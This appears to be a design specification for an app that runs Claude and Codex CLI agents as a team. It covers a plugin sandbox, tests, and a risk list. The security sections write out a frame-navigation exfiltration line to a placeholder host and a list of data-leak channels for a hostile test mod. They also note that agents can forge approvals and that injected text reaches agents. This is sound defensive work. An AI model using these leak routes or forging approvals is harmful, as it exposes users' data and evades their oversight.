| N14 | A Codex agent acts on a message that the Stop hook delivers, when the role instructions explain it | CLOSED on 2026-11-21, PROBED live in the real app: Codex `gpt-6-luna`, low effort, the real role instructions of the app (`team_instructions`). A message row waited while Codex wrote a story. At its `Stop` the app returned the `block` answer with the text "This is not an error. Messages from your team arrived while you worked..." and a `> Please say the word <W> in your next reply.` body. Codex showed "Blocked by hook", kept the same turn, called `tower.send` with the word and then said it, 3 of 3 times (KIWI, LIME, FIG; KIWI in one session, LIME and FIG in a second session). The status stayed `working` through each block. Codex has `stop_hook_active`, so the guards are the same as for Claude. The first gate 1 probe saw Codex call the same text untrusted, with no role instructions. Decision: the Stop hook delivers to Codex too. Evidence: `/tmp/agent-tower-review/gaps/stop-probe/` (`run1/rollout.jsonl`, `run2/rollout.jsonl`, `analyse.py`) |
| N15 | Nested worktrees: parent `CLAUDE.md` loading, test runners that collect `.swarm/worktrees/` | Changed in M3 (2026-11-21): the session stays in the main checkout, so Claude loads the `CLAUDE.md` of the main checkout as before. A worktree copy of `CLAUDE.md` loading when an employee reads files in the worktree, and test runners that collect `.swarm/worktrees/`: NOT TRACED |

Probes of V1.0 (2026-11-23). The reports are in `.swarm/reports/`. The probe code is not merged.

| # | Item | Result |
|---|---|---|
| P1 | A sandboxed frame from a custom URI scheme in the real app on Linux (`T-5.md`) | PROBED in the real binary under Xvfb, WebKitGTK 2.52.6, tauri 2.12.7. A module loads if each response has `Access-Control-Allow-Origin`. The frame has no `__TAURI_INTERNALS__`. `postMessage` works in the two directions; the origin of the frame is opaque. A CSP header blocks `fetch` and `<img>` to a host that is not listed. TWO LIMITS: (1) the frame has the raw IPC channel, and only the invoke key stops a command; with the key, a frame ran a command. An ACL cannot give a frame fewer rights than the window. (2) a CSP does not stop a frame that navigates itself: the data left in the URL |
| P1b | A control for the navigation of a frame, and a CSP for the main window | NOT TRACED. Defined in 11.10. It must pass before V1-M3. 11.6 says what V1-M3 ships if it fails |
| P2 | Move a live terminal; drag over a frame (`T-6.md`) | PROBED in Chromium only, on the mock page. A DOM move keeps the xterm instance, the scrollback and the attach; it loses the keyboard focus. A new mount keeps the session but replays at most 256 KB. A drag over a frame stops without a cover layer; pointer capture does not help; a cover layer works. The real app (WebKitGTK): NOT TRACED, see P2b |
| P2b | The P2 checks in the real app window | NOT TRACED. Defined in 11.10. It must pass before the acceptance of V1-M1 |
| P3 | A file watcher on the config folder; reload of one frame (`T-7.md`) | PROBED in Rust tests and in Chromium, not in the app. `notify` 8.2: a save gives one event after a debounce of 100 ms for each mod. Events of the kind `Access` must be ignored, or a read makes a reload loop. Only the frame of the changed mod reloads |
| P4 | `dockview-core` against a hand-written tree (`T-8.md`) | PROBED in Chromium and in WebKitGTK 2.52.6 (MiniBrowser), not in the app window. The hand-written tree with an overlay layer keeps a frame and the terminal alive in 8 of 8 moves, with 0 reloads. Each DOM move of a frame reloads it, in the two engines. A terminal that is hidden with `display: none` resizes to 11 x 7; the overlay layer avoids this |

## 9. Points closed by the operator (2026-11-19)

| # | Question | Answer |
|---|---|---|
| O1 | One CEO for each floor, or one for the building? | One for each floor |
| O2 | Who can message whom? | Each employee can message each other employee of the floor (4.4) |
| O3 | Who merges a task branch? | The Project Manager, with `task_merge` (4.8) |
| O4 | Where is the task board on the screen? | A column on the right side (5) |
| O5 | Platforms | Ubuntu first. Windows and macOS are possible later, not a requirement |
| O6 | Does a manager see the full transcript of a report? | No. The employee writes a report file and refers to it (4.10) |

| O7 | Codex sandbox on this machine (4.7) | Option B for M1 and M2. Option A (AppArmor profile for `bwrap`) was to be tested before M3; if it worked, it would become the rule. Decision for M3 (2026-11-21): option B stays. Update of 2026-11-21: the operator added the AppArmor profile (option A) with `sudo`; that step is DONE. The app side was first behind a switch that was OFF by default (Settings, "Codex sandbox"; `[codex] sandbox`; the command `codex_sandbox_probe`); the default changed later on 2026-11-21 (see the decision below). Option A is PROBED live on 2026-11-21 (evidence in `/tmp/agent-tower-review/sandbox/`, 6 real Codex sessions with `gpt-6-luna`): see 4.7 and N6. **DECISION OF THE OPERATOR, 2026-11-21 (after the recommendation below): the default is "on when the app's test says that the sandbox works".** Built as three stored states: Automatic (no key; the default), Always (`sandbox = true`) and Never (`sandbox = false`), see 4.7 and `docs/ipc-final.md`. The recommendation was: make it "on when the probe says `works`, off when it does not", and keep the switch so that the operator can turn it off. Reason: the sandbox gives real enforcement of `read_only` and `edit_in_worktree` that the instructions alone do not give, and the live test showed no loss (hooks, MCP, resume, review commit, merge, and the question all work). Two conditions: (1) the profile feature of Codex is beta, so rerun `the_real_codex_*` tests when the Codex version changes; (2) answers 1 and 2 of the permission question and a model that asks on its own are NOT TRACED. The operator accepted this on 2026-11-21, so the default is now "Automatic". The exact flags and what is `NOT TRACED` are in 4.7 |
| O8 | Tasks in git | Not now. Tasks stay in `state/floor.db` only. The `task_events` table keeps the full history, so a text log (`.swarm/tasks/events.jsonl`, merged by git, SQLite built from it) can be added later. To keep that possible, task IDs are time-based and random (ULID), not a counter |

## 10. Risks

1. **Token cost.** Each employee is a full CLI session. A hierarchy of five agents costs much more than one agent. The loop limit and the "stop when done" rule are the first controls. A cost view comes in M5.
2. **CLI changes.** Hook payloads, flags and TUI behaviour can change with a CLI update. The adapters isolate this. The M0 probes stay in the repository as a check to run after each CLI update.
3. **Manager quality.** The CEO and the PM add a relay step that can lose detail. The instructions must tell managers to pass the request of the operator word for word, and to link tasks instead of rewriting them.
4. **PTY injection timing.** A message typed into a TUI at the wrong moment can mix with operator typing. The app injects only at `idle` and not while the operator types in that tab.
5. **Vendor terms.** The app drives the CLIs with the subscriptions of the operator, for personal use. A public release needs a check of the terms of each vendor. NOT TRACED.
6. **Storage.** One Claude transcript was about 600 KB after a few short turns (PROBED). The PTY logs come on top. The logs have a size limit.
7. **Usage limits.** Each employee uses the subscription limits of its CLI. The gate 1 probes alone used a visible part of the weekly Codex limit.
8. **Paste into a dialog.** A paste with Enter can approve a permission prompt (PROBED). The rules of 4.5 are the control. A change in those rules needs a new probe.
9. **One control between a mod and the commands (V1.0).** A mod frame has the raw IPC channel. Only the invoke key of Tauri stops it (PROBED, P1). A script injection in the main window, or host code that gives a Tauri object to a frame, gives a mod each command, `pty_write` included. The rules K1 to K5 and their tests are the control (11.6, 11.9). A second control (the isolation pattern of Tauri, or a separate webview for mods) is NOT TRACED and is a later option.
10. **A mod that reads can send out (V1.0).** Until probe P1b passes, a mod with `floor:read` can send task text and message previews out of the machine by a navigation of its frame (PROBED, P1). No text of the app can promise the opposite before P1b passes.
11. **A mod gives work to agents (V1.0).** A mod with `tasks:write` makes tasks that employees act on, with the rights of the employee. The review dialog must say this in plain words.
12. **A forged approval (V1.0).** An agent with the file rights of the user can edit the approval record. The approval is hard to forge, not impossible to forge.
13. **Frozen names (V1.0).** Each public mod, layout and theme depends on the names of 11.11. A rename of the product after V1-M2 changes the token prefix, the SDK object and the folder in each of them.

14. **The migration to projects (V1.0, 12.2).** It moves the database and the reports of each existing floor, the floor of this team too. It is one way. The backup copy, the "done" mark written last, and the tests J-1 and J-2 are the controls.
15. **A second wait in each tool call (V1.0, 12.4).** The `PostToolUse` hook waits for an answer of the app. A slow app slows each tool call of each agent. The answer limit and an immediate answer when no message waits are the controls.

## 11. V1.0: mods, SDK, custom layout, theme, install

Status: written for gate 1 of V1.0 (2026-11-23). Inputs: the reports `T-2.md` (architecture brainstorm), `T-3.md` (UX brainstorm), `T-5.md` to `T-8.md` (probes) in `.swarm/reports/`. The screens and the texts are in `docs/design/v1-layout-mods-theme.md` ("the design note"). The public contract is `docs/ipc-mods.md` ("the contract"). This section holds the decisions, the rules and the proofs. It does not repeat the schemas of the contract.

### 11.1 Name and paths (the one place)

DECISION V1 (default, operator can change at gate 1). A rename of the product changes this table, and the placeholder table at the top of the contract. The operator has a new name in mind (candidates: Shellco, Holdco, Skelcrew); it is open.

| What | Value |
|---|---|
| Product name on the screen | Agent Tower |
| Program name | `agent-tower` (`src-tauri/Cargo.toml:2`) |
| User folder (for a person and an agent) | `~/.config/agent-tower/` (`$XDG_CONFIG_HOME/agent-tower/` when the variable is set) |
| State folder (for the app only) | `~/.config/dev.agenttower.app/`: the app config folder of Tauri (`src-tauri/src/lib.rs:164`, `src-tauri/tauri.conf.json:5`). It exists today |
| Install prompt | `Read ~/.config/agent-tower/AGENTS.md, then add this mod: <url>` (also "this layout", "this theme") |
| URI scheme of a mod frame | `tower-mod` |
| SDK object | `tower` |
| Token prefix | `--tower-` |

The last three rows hold a part of the name and freeze at V1-M2 and V1-M3 (11.11). So the name must be final before V1-M2 ships, or the operator accepts that `tower` stays in the API after a rename.

### 11.2 Decisions

V1 to V13 are **DECISION (default, operator can change at gate 1)**. They are the 13 recommendations that the CEO gave for this spec. The design note has the same 13 as D1 to D13.

| # | Decision |
|---|---|
| V1 | The name is "Agent Tower" and the user folder is `~/.config/agent-tower/` (11.1). |
| V2 | The order is V1-M1 layout, V1-M2 themes, V1-M3 read-only mods, V1-M4 mods that act. There is no layout that is fixed in code before V1-M1. This row is a decision of the operator (2026-11-23), not a default. |
| V3 | A built-in panel is a compiled Svelte component that follows the panel contract: the same registry, replaceable in a layout. It is not a folder of files that a user edits (11.3). |
| V4 | A third-party mod runs in a sandboxed frame. It has no shell, no file system and no terminal access in V1.0. There is no "trusted mod" class in V1.0 (11.13). |
| V5 | A new mod is off until the operator approves its capabilities. A local mod stays on when its files change, if its capabilities do not change (contract, section 3). |
| V6 | The attention strip is core: a fixed app bar above the layout. |
| V7 | A structure change of the layout needs the edit mode. Resize always works. |
| V8 | One global set of named layouts. Not one set for each floor. |
| V9 | The operator can remove the building panel. The app bar has a floor menu at all times. |
| V10 | A theme sets `--tower-*` tokens: they are the contract. An optional `user.css` has no guarantee. Safe mode exists. |
| V11 | The pixel art keeps its night palette, in a scene frame. Art packs come later. |
| V12 | No pop-out window and no floating panel in V1.0. |
| V13 | Linux only for V1.0. Each PROBED fact of this section is for Linux with WebKitGTK. |

Decisions of this spec that are not in the list of 13. Each one is **DECISION (default, operator can change at gate 1)**:

| # | Decision | Reason |
|---|---|---|
| V14 | Two folders: the user folder for mods, layouts and themes, and the state folder for the approval record, the storage of the mods and the changed copy of a layout. | An agent reads `AGENTS.md` and works in the user folder. The records that give rights are not there. |
| V15 | The app never changes a layout source. The changes of the operator are a changed copy in the state folder. "Reset" deletes it. | The same rule for a built-in layout and an installed one. An update of an installed layout does not fight with the edits of the operator. |
| V16 | `employees:write` is not in V1.0. | An employee file holds its permission policy and its role text. D6: a mod never changes the permission policy. |
| V17 | A mod cannot send a first message with `sessions.start`, and cannot send a message to an employee. | A text that an agent reads is an order to an agent with a shell. The paste rules of 4.5 are a foundation; a new path needs its own decision. |
| V18 | The SDK has its own data types. They are not the internal views of the UI. | An internal view changes at each milestone. A public type must not. |
| V19 | In V1-M1 a built-in panel can read the UI store directly. In V1-M3 the panels `team-activity` and `task-board` (its read path) move to the `tower` interface. | Speed first for V1-M1. The two panels prove the SDK with real use before a third party depends on it. |

### 11.3 What is core and what is a mod

Core, not removable, not a panel:
- The agent CLI container: the session tabs and the terminal (`Tabs.svelte`, `TerminalArea.svelte`, `TerminalPane.svelte`). It is the leaf `{"core": "terminal"}` of a layout: exactly one, it can move, it cannot be removed.
- The app bar: the attention strip, the floor menu, the layout menu, "Mods", "Settings" (design note, section 3). Reason, VERIFIED: the strip shows a question and a request of any known floor (`ui/src/lib/components/TopStrip.svelte:5-8`), and the Settings button is in the building column today (`BuildingColumn.svelte:62-80`).
- The layout host, the broker, the theme engine, the toasts, the modal dialogs, the Mods window, the debug paste bar.

Built-in panels, 8 (agreed with Ines; the ids and sizes are in the contract, 7.3): `office-header`, `agents`, `team-activity`, `building`, `floors`, `office-room`, `hierarchy`, `task-board`.

The panel contract, for a built-in panel and a mod panel:
- A registry entry: the full id, `title`, `icon`, `min`, `single`, `place`.
- The layout places it by its id. The operator can add it, move it, remove it and put another panel in its place.
- An error stays in its slot. A mod panel is a frame. A built-in panel has a Svelte error boundary (the project has Svelte `^5.56.3`, `ui/package.json:31`). NOT TRACED: a boundary catches an error of rendering; an error in an event handler is not tested. The slot shows an error card in the two cases (design note 6.1).
- A mod panel talks to the app through `tower` only. A built-in panel follows V19.

### 11.4 The layout host

The file format and its rules are in the contract, section 7. The gestures are in the design note, sections 4 and 5.

1. **The tree is the state.** The host draws the tree of the layout file. Each change of the operator is an operation on that tree (move a leaf to one of the drop zones, remove, add, resize, change the active tab, collapse). After each operation the host puts the tree in its normal form (contract 7.2, rules 2 and 3) and saves the changed copy (V15).
2. **One overlay layer.** The content of each leaf (a built-in panel, a mod frame, the terminal) lives in one flat layer. The tree draws empty slots. The host puts each content box over its slot by position. A change of the tree moves no content node in the DOM (PROBED, P4: `HandTree.svelte` mode `overlay`, 0 reloads in 8 moves in Chromium and WebKitGTK).
3. **A frame node never moves in the DOM.** A move reloads the frame (PROBED, P4, the two engines).
4. **The terminal is never mounted again by a layout change.** One `TerminalPane` stays mounted for each session. With the overlay layer its node does not move. If a later design must move it, a DOM move of its wrapper is permitted (PROBED in Chromium, P2: same xterm instance, `session_attach` 1 time) and the host must give the focus back to the terminal after it (P2, finding 1). A new mount is not permitted: it replays at most 256 KB of scrollback and loses the scroll position (P2; `crates/core/src/app/live.rs:52`, cited by `T-6.md`).
5. **A hidden leaf stays alive.** A leaf of a tab that is not active keeps its last box with `visibility: hidden`. It is not resized and not reloaded (PROBED, P4: with `display: none` a terminal resizes to 11 x 7).
6. **A cover layer during each drag.** From the pointer-down to the pointer-up of a drag (a panel or a resize handle), a layer covers all content. Without it a frame takes the pointer events and the drag stops (PROBED in Chromium, P2). The host uses pointer events, not the HTML5 drag API (HTML5 drag over a frame is NOT TRACED, P2 finding 8). `ResizeHandle.svelte` uses pointer capture today; over a frame that is not sufficient (P2 finding 7), so it gets the cover layer too.
7. **Edit mode** is a state of the host (V7). Off: resize, tab clicks and collapse work. On: drag, drop zones, close buttons work, and the content of each panel is inert.
8. **Sizes.** A size is pixels or a weight. The rules that follow the window today (`ui/src/lib/sizes.ts`, `ui/src/lib/layout.svelte.ts:63-77`) go away. The minimums stay, as the `min` of each panel.
9. **The app bar is outside the tree.** No layout can hide it.

What goes away, VERIFIED: the fixed grid (`ui/src/routes/+page.svelte:82-104`, `:126`, `:132`), the DOM measure with fixed selectors (`+page.svelte:29-39`), the 5 sizes in `localStorage` (`ui/src/lib/layout.svelte.ts:25`, `:55-61`), the section that joins 6 components (`ui/src/lib/components/Office.svelte:69-88`), the office tab state (`ui/src/lib/store.svelte.ts:196`), which becomes the active tab of a stack.

### 11.5 Themes

The file format, the token list and the rules are in the contract, section 8. The screens are in the design note, section 7.

- A theme file sets `--tower-*` tokens on `:root`. The app reads only these. The theme `night` is the look of today.
- The work that comes first in V1-M2, VERIFIED: rename the variables of `ui/src/app.css:3-28` and `:184-190`; add tokens for the radius, the border width and the space (today `border-radius: 6px` is a literal, `app.css:74`); remove the colour literals of the components (70 hex literals by the count of T-2); remove the second copy of the status colours in TypeScript (`ui/src/lib/office-layout.ts:22`); build the xterm theme from tokens (`ui/src/lib/terminal.ts:40-62`).
- A token value with `url(` is refused, because the value goes into the style of the main window.
- `user.css` is free CSS for the main window. It has no contract. Safe mode does not load it.
- Safe mode: `agent-tower --safe`, or `Ctrl+Shift+0` in the app. The built-in layout `default` with no changed copy, the theme `night`, no `user.css`, no third-party mod. Nothing is deleted. The sessions keep running.

### 11.6 Security

**The risk.** A script in the main window can call each of the 40 commands of the shell (`src-tauri/src/lib.rs:100-141`), with `pty_write` (`:111`), `session_start` (`:107`), `debug_paste` (`:114`) and `floor_permissions_set` (`:137`). It can type into an agent that has a shell, and it can remove the permission policy of 4.7. So a mod must not run in the main window.

**The model.** A mod runs in `<iframe sandbox="allow-scripts">`, from the scheme `tower-mod`, with a CSP header on each response. It talks to a broker in the main window with `postMessage`. The broker checks the approved capabilities and calls the host (contract, sections 5 and 6).

**Fact 1 (PROBED, P1): one control.** The frame has no `__TAURI_INTERNALS__`, but it has the raw channel `window.webkit.messageHandlers.ipc`. A raw message with a wrong key stops in Tauri. A raw message with the invoke key runs the command. Tauri cannot see which frame sent a message, and an ACL applies to the window as a whole. So the rule is:

> The main window never gives the invoke key, a Tauri object, a function or a `MessagePort` to a frame. The broker is the only code that talks to a frame, and it posts plain JSON only.

The five rules K1 to K5 that make this checkable are in the contract, 6.4. The tests that prove them are K-1 to K-4 in 11.9. NOT TRACED: where the invoke key is in the main window, and if a script of the main window can read it as a value. The rules do not depend on the answer.

**Fact 2 (PROBED, P1): a CSP does not stop a frame that navigates itself.** `location.href = "http://<host>/?data=..."` in a frame with the strict CSP sent the request. The sentence of `T-2.md` section 5, that only the pair `floor:read` + `net:<host>` can send data out, is wrong for a CSP alone.

No control is proven today. The spec chooses these controls, and probe P1b (11.10) must prove them before V1-M3:

| # | Control | State |
|---|---|---|
| N1 | The CSP of the main window has `frame-src tower-mod:`. In the CSP standard, `frame-src` applies to each navigation of a child frame. | NOT TRACED in WebKitGTK |
| N2 | A navigation handler on the Rust side refuses each navigation of a frame to an address outside `tower-mod://localhost/`. | NOT TRACED: if the handler of Tauri sees a navigation of a child frame on WebKitGTK |
| N3 | The `sandbox` attribute has `allow-scripts` only: no form submit, no pop-up, no top navigation, no download. The mod CSP has `form-action 'none'`, `base-uri 'none'`, `frame-src 'none'`. | The sandbox flags are standard. NOT TRACED here |
| N4 | The host counts the `load` events of each frame. A load that the host did not start stops the broker for that frame and removes it (contract 6.1). | Design. It limits what a frame gets after a navigation. It does not stop the first request |

P1b passes when N1 or N2 stops each navigation of the test list, and no other channel of the list reaches the listener.

**What V1-M3 ships if P1b fails.** V1-M3 ships. Its mods are read-only, so the damage is that floor data leaves the machine. The trust text changes, not the architecture:
- `floor:read` has the level 3 "high" in the review dialog.
- The dialog says for `floor:read`: the mod can read the floor and can send it out of this computer.
- No text of the app says that a mod cannot use the network.
- N3 and N4 stay.
- V1-M4 (`net:<host>` as a separate, weaker-or-equal right) is then decided again at its own gate.

If P1b passes, the dialog can say "This mod cannot use the network." for a mod with no `net:` capability.

**The CSP of the main window.** Today it is `null` (`src-tauri/tauri.conf.json:21`). V1-M3 needs one for N1, and rule K4 is weaker without one. The candidate:

```
default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob:;
font-src 'self' data:; connect-src 'self' ipc: http://ipc.localhost; frame-src tower-mod:;
object-src 'none'; base-uri 'none'
```

NOT TRACED: that the app works with it (the inline styles of Svelte, the logo images, the IPC of Tauri, the dev server on `http://localhost:1420`). It is a part of P1b. It also limits what `user.css` and a theme can load.

**Approval.** The rules are in the contract, section 3. The broker uses the approved list, never the list of the manifest. The scheme handler serves the files of a mod only when the mod is enabled and the hash of its folder is the approved hash.

**Limits that stay, stated plainly:**
- The sandbox protects against the code of a mod at run time. It does not protect against the agent that installs the mod. That agent has the file rights of the user and can edit the approval record. This is the trust that the operator gives an agent with a shell today.
- "Local mod" means "no `source` field". A mod says this itself. It sets only the first value of the switch `keep_on`, which the operator sees in the review dialog.
- A floor employee can install a mod if its permission mode lets it write in the user folder. NOT TRACED: which permission modes of 4.7 allow that write. The review in the app is the control.
- `tasks:write` lets a mod give work to an employee (risk 11 of section 10).

### 11.7 Install and the watcher

- The app writes `AGENTS.md`, `tower.d.ts`, `tokens.css` and `builtin/` into the user folder at each start (contract, sections 1 and 10).
- An agent copies files into `mods/`, `layouts/` or `themes/` and runs `agent-tower check <path>` (contract, section 11). The app never downloads.
- The watcher sees the change in about 100 ms and sends `mods-changed` (contract, section 9; PROBED, P3). The UI shows a toast. A new mod is off (V5).
- "Remove" in the app deletes the mod folder, its record and its storage, after a person confirmed. "Update" copies a prompt for an agent.
- `check` needs argument handling that the binary does not have today (`src-tauri/src/main.rs:4-6`). It runs before the single-instance lock (`src-tauri/src/lib.rs:166-171`), so it works while the app runs.
- No registry and no gallery in V1.0.

### 11.8 What changes in the code

| Where (VERIFIED) | Change | Milestone |
|---|---|---|
| `ui/src/routes/+page.svelte:82-104` | The fixed grid becomes the app bar and the layout host | V1-M1 |
| `+page.svelte:29-39`, `ui/src/lib/layout.svelte.ts`, `ui/src/lib/sizes.ts` | The sizes move to the layout file. The minimums become panel `min` values | V1-M1 |
| `ui/src/lib/components/Office.svelte:69-88`, `BuildingColumn.svelte` | Split into the 8 panels. `TopStrip` and the Settings button move to the app bar | V1-M1 |
| `ui/src/lib/components/TerminalArea.svelte`, `TerminalPane.svelte`, `Toasts.svelte` | The terminal lives in the overlay layer. The toasts follow the box of the terminal leaf (`Toasts.svelte:2-5` anchors them to the terminal area) | V1-M1 |
| `src-tauri/src/lib.rs:100-141` | The new commands and the event of the contract, section 9 | V1-M1 to V1-M3 |
| `src-tauri/src/main.rs:4-6`, `lib.rs:164-171` | Arguments: `check`, `--safe`. The user folder | V1-M2 (`--safe`), V1-M3 (`check`) |
| `ui/src/app.css`, the components, `office-layout.ts:22`, `terminal.ts:40-62` | Tokens (11.5) | V1-M2 |
| A new core module next to `crates/core/src/app/floors_watch.rs` | The watcher, the validation, the approval record, the storage | V1-M1 (layouts), V1-M2 (themes), V1-M3 (mods) |
| `src-tauri/tauri.conf.json:21` | A CSP for the main window | V1-M3 (after P1b) |
| `ui/src/lib/ipc.ts:42-48`, `:71-76`, `ui/src/lib/mock.ts` | The mock backend gets the new commands, so the mock page and the e2e tests have layouts, themes and mods | each milestone |
| `ui/src/lib/store.svelte.ts` | The broker reads it through one facade (contract 5.3) | V1-M3 |

Contracts: `docs/ipc-mods.md` is new. The contracts that exist do not change. `senior-engineer` completes the JSON shapes of its section 9.

### 11.9 Milestones: acceptance and proofs

The acceptance test of each milestone is the list of actions of a person in the design note, section 10. All of them run at 1280 x 800, on Linux, in the real app. This section gives the tests that prove each milestone, and for each test the broken build on which it must go red. A test that cannot go red on its broken build is not accepted.

Test levels: "unit" = `vitest` in `ui/` or `cargo test`; "mock e2e" = the mock page in Chromium (`ui/package.json`, script `e2e`); "app" = the real binary under Xvfb, as `probes/p1/run.sh` of P1 did; "hand" = a person in the real window, with a written checklist (the product tester).

**V1-M1, layout.** Acceptance: design note 10, M1, steps 1 to 21.

| Test | Level | Proves | Must go red on |
|---|---|---|---|
| L-1 | unit | The layout validation: the rules of the contract 7.2, one case for each rule | A validator that accepts a file with no terminal leaf, or with two |
| L-2 | unit, with random operation lists | After each list of move, remove, add, resize: the tree is valid and in normal form, and has exactly one terminal | An operation "remove" that can remove the terminal; a move that leaves a `row` in a `row` |
| L-3 | unit | Sizes: pixels, weights, `min`, the collapse order of a small window (design note 4.5) | A resolver that gives the terminal less than its minimum at 900 px |
| L-4 | unit (Rust) | `layout_save` writes the changed copy in the state folder; the source file has the same bytes after it; `layout_reset` deletes the copy | A `layout_save` that writes into the user folder |
| L-5 | mock e2e | A switch of the layout and 3 moves in the edit mode with a live session: `session_attach` was called 1 time in total, and the xterm instance is the same (the counters of P2) | A host that mounts `TerminalPane` again |
| L-6 | mock e2e | With a test frame as a leaf: 0 new `load` events of the frame after 8 moves and a tab switch (the counters of P4) | A host that puts the content in the slot (the mode `reparent` of P4) |
| L-7 | mock e2e | A drag that ends over a test frame: the page gets the pointer-up and the leaf lands (the counters of P2) | A build with no cover layer |
| L-8 | mock e2e | In the layouts `default` and `focus`, and in a layout with no building, a question of another floor turns the app bar amber | An app bar that is a panel of the layout |
| L-9 | mock e2e | The first start shows the default layout: the left column has `office-header`, `agents`, `team-activity`, `building` from the top | A default layout file with another order |
| L-10 | hand, in the app (P2b) | The checks of P2b (11.10) | — (a checklist; it is the WebKitGTK proof that P2 does not give) |

**V1-M2, themes.** Acceptance: design note 10, M2, steps 1 to 9.

| Test | Level | Proves | Must go red on |
|---|---|---|---|
| T-1 | unit | The theme reader: only `--tower-*` of `:root`; a value with `url(` is refused; an unknown token is ignored; the count of lines that cannot be read | A reader that passes `url(http://x)` to the page |
| T-2 | unit | Each token of the contract 8.3 has a default; the generated `tokens.css` is equal to the list | A token that is added to the code and not to the list, or removed from the list |
| T-3 | unit, a scan of the source | No colour literal in a component, except a list of allowed files (the scene art) | A new `#fff` in a component |
| T-4 | unit | The xterm theme is built from the `--tower-term-*` tokens | A terminal that keeps the constant of today |
| T-5 | unit | The contrast function gives the 3 warnings of the design note 7.4 at the limits | A function that never warns |
| T-6 | unit (Rust) | The watcher: a read gives no event (`c_a_read_gives_no_event` of P3); a save by temp file and rename gives 1 event; with a window of 0 ms the same save gives more (the control of P3) | A watcher with no `Access` filter; a watcher with no debounce |
| T-7 | mock e2e | With a `user.css` that hides the layout host, `Ctrl+Shift+0` gives a usable app with the safe-mode bar; the session count does not change | A safe mode that loads `user.css` |
| T-8 | unit (Rust) | `--safe`: `ui_state_get` gives `safe: true`, `user_css_get` gives null, and no stored setting changes | A safe mode that writes the settings |

**V1-M3, mods that read.** Acceptance: design note 10, M3, steps 1 to 11. P1b must have a result before this milestone starts.

| Test | Level | Proves | Must go red on |
|---|---|---|---|
| K-1 | app | A hostile test mod sends raw messages on `window.webkit.messageHandlers.ipc` with guessed keys and calls each SDK method. No command with the marker of the test reaches a handler. The test has a second run, "leak": the build gives the real key to the test mod, and then the command MUST reach the handler | The run "leak" is the broken build: there the first assertion must fail. A K-1 that passes in the run "leak" is a broken test |
| K-2 | unit | The function of rule K2: a value with a function, a `window`, a Tauri `Channel` or a `MessagePort` in it comes out as plain JSON with none of them | A broker that posts its input object as it is |
| K-3 | unit, a scan of the source | `__TAURI` and `@tauri-apps/api` are in `ui/src/lib/ipc.ts` only; `postMessage` to a frame window is in the broker module only; no `{@html}` and no `innerHTML` takes a mod string | An import of `@tauri-apps/api` in the broker; a toast that renders a mod string as HTML |
| K-4 | unit | Each method of the table of the contract 5.3, called with no capability, gives `no_capability`. The test reads the table: a method with no row, or a row with no test, fails | A new method that is added with no capability |
| S-1 | unit (Rust) | The manifest validation, one case for each rule of the contract section 2; `check` gives the exit status 0, 1, 2 | A validator that accepts a reserved capability such as `terminal:write` |
| S-2 | unit (Rust) | The scheme handler: `..`, an absolute path and a symbolic link out of the folder get 403; a mod that is off gets 403; a mod whose folder hash is not the approved hash gets 403; each response has the CSP and the `Access-Control-Allow-Origin` header | A handler that serves a mod that is off |
| S-3 | unit (Rust) | The state table of the contract section 3, one case for each row | A file change with a new capability and `keep_on` true that stays enabled |
| S-4 | app | The hostile test mod tries each item of the list of P1b. The listener that is not listed gets no request. This is P1b as a permanent test. A control run with the control off must show the request | A build with no `frame-src` in the CSP of the main window (if N1 is the control that P1b proved) |
| S-5 | mock e2e | Two test mods; a file change of the first reloads its frame only (the tokens of P3 check (c)) | A host that reloads each frame on `mods-changed` |
| S-6 | mock e2e | A conformance mod calls each read member of the SDK and shows the values; the test compares them with the data of the mock floor | A member that returns an internal view with more fields than its type |
| S-7 | unit | The generated `tower.d.ts` is equal to the types of the contract 5.1 and 5.2 | A member in the SDK that is not in the contract |
| S-8 | mock e2e | A frame that navigates (a second `load` that the host did not start): the broker stops for it and the slot shows the card "stopped" | A broker that keeps the answers going after a navigation |

**V1-M4, mods that act.** Acceptance: design note 10, M4, steps 1 to 5.

| Test | Level | Proves | Must go red on |
|---|---|---|---|
| W-1 | unit | Each write method calls exactly the command of the table of the contract 5.3, with the arguments of the mod and nothing more | `sessions.start` that passes a text as `firstMessage` |
| W-2 | unit (Rust) | The `connect-src` of a mod comes from the approved capabilities | A header that is built from the manifest of a mod that waits for a review |
| W-3 | unit (Rust) | An update that adds `sessions:control` turns the mod off; one that removes a capability keeps it on | The opposite |
| W-4 | mock e2e | `floors.open` with a path that is not in `floors.list()` is refused | A broker that passes each path to `floor_open` |
| W-5 | app | With `net:127.0.0.1:<p>`, a `fetch` to that listener works and a `fetch` to another port does not (the check (d) of P1) | A CSP with `connect-src *` |

### 11.10 Probes that are still necessary

The tech lead describes them. The project manager gives them to `senior-engineer` or `frontend-engineer`.

**P1b — navigation of a frame, and the CSP of the main window. Before V1-M3.** Use the harness of P1 (`probes/p1/` in the worktree of T-5; the real binary under Xvfb; the frame with `sandbox="allow-scripts"` and the strict mod CSP of the contract 6.2; a listener that is not listed).

1. The instrument check: with no control, the listener gets the request of `location.href` (this is the result of P1).
2. Control N1 alone: add `frame-src <scheme>:` to the CSP of the main window. Control N2 alone: a navigation handler on the Rust side. First find, in the code of tauri 2.12.7 and wry 0.57.3, if a handler sees a navigation of a child frame on WebKitGTK; cite `path:line`.
3. For each control, the frame tries each item, one at a time: `location.href`, `location.replace`, a `<meta http-equiv="refresh">` that the script adds, a click on `<a href>`, a click on `<a target="_top">`, a form submit, `window.open`, a nested `<iframe src>`, `navigator.sendBeacon`, `new WebSocket`, `<link rel="prefetch">`, `<link rel="preconnect">`, `<link rel="dns-prefetch">`, `<a ping>`, an inline style with `background: url(...)`, `<video src>`, and `RTCPeerConnection` with a STUN address (if the API exists in the frame).
4. Report for each item and each control: did the listener get a request. For `dns-prefetch`, say if the check can see a DNS query; if not, write NOT TRACED.
5. The CSP candidate of 11.6 on the main window: the app starts, a floor opens, a session starts and its terminal works, a floor logo shows, the mock page works, and `pnpm tauri dev` works (say which CSP the dev mode needs).

Pass: with N1 or N2, the listener gets no request for each navigation item of step 3, and step 5 works. Each other item that still reaches the listener is listed, and gate 1 or the gate of V1-M3 decides on it.

**P2b — the terminal and the drag in the real window. Before the acceptance of V1-M1.** P2 ran in Chromium only. In the real app on Linux (WebKitGTK), with the layout host of V1-M1 and a real Claude or Codex session:

1. Switch the layout and move a panel 3 times. The session keeps running. The text and the scroll position of the terminal are the same. `session_attach` ran 1 time.
2. After the edit mode ends, the keyboard focus is in the terminal (rule of `ui/src/lib/focus.ts`).
